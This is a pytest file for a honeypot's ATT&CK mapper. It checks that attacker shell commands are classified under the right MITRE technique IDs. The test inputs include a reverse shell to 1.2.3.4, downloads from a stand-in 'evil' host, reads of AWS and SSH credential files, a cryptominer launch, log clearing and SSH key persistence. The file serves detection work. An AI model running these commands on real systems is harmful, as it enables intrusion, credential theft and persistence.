"""P6 part 1: ATT&CK rule table maps segments to the right technique ids."""
from __future__ import annotations

import pytest

from honeypot.attack import AttackMapper

M = AttackMapper()

REQUIRED = {
    "T1059.004", "T1105", "T1053.003", "T1098.004", "T1082", "T1033", "T1087",
    "T1057", "T1049", "T1016", "T1083", "T1552.001", "T1552.004", "T1548.003",
    "T1070.003", "T1222.002", "T1496", "T1021.004", "T1110",
}


def test_all_required_techniques_covered():
    assert REQUIRED.issubset(set(M.technique_ids()))


@pytest.mark.parametrize("cmd,expected", [
    ("wget http://evil/x", "T1105"),
    ("curl -O http://evil/x", "T1105"),
    ("crontab -l", "T1053.003"),
    ("cat /etc/passwd", "T1087"),
    ("whoami", "T1033"),
    ("uname -a", "T1082"),
    ("ps aux", "T1057"),
    ("netstat -tulpn", "T1049"),
    ("ifconfig", "T1016"),
    ("ls -la /root", "T1083"),
    ("cat ~/.aws/credentials", "T1552.001"),
    ("cat ~/.ssh/id_rsa", "T1552.004"),
    ("sudo -l", "T1548.003"),
    ("history -c", "T1070.003"),
    ("chmod 777 /tmp/x", "T1222.002"),
    ("./xmrig -o stratum+tcp://pool", "T1496"),
    ("ssh root@10.0.0.9", "T1021.004"),
    ("echo key >> ~/.ssh/authorized_keys", "T1098.004"),
    ("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "T1059.004"),
])
def test_segment_maps_to_technique(cmd, expected):
    assert expected in M.techniques_for_command(cmd), \
        f"{cmd!r} -> {M.techniques_for_command(cmd)}"


def test_segment_can_map_to_several_techniques():
    tids = M.techniques_for_command("wget http://x/m -O /tmp/m && chmod +x /tmp/m")
    assert "T1105" in tids and "T1222.002" in tids


def test_scorer_patterns_map_to_techniques():
    assert set(M.map_scorer_patterns(["download_and_execute"])) == {"T1105", "T1059.004"}
    assert M.map_scorer_patterns(["credential_harvesting"]) == ["T1552.001"]
    assert M.map_scorer_patterns(["ssh_key_theft_attempt"]) == ["T1552.004"]


def test_coverage_report():
    cov = M.coverage(["wget http://x", "crontab -l", "cat /etc/passwd", "frobnicate"])
    assert cov["fired"]
    assert "frobnicate" in cov["unmatched_commands"]
    assert "T1105" in cov["techniques_seen"]
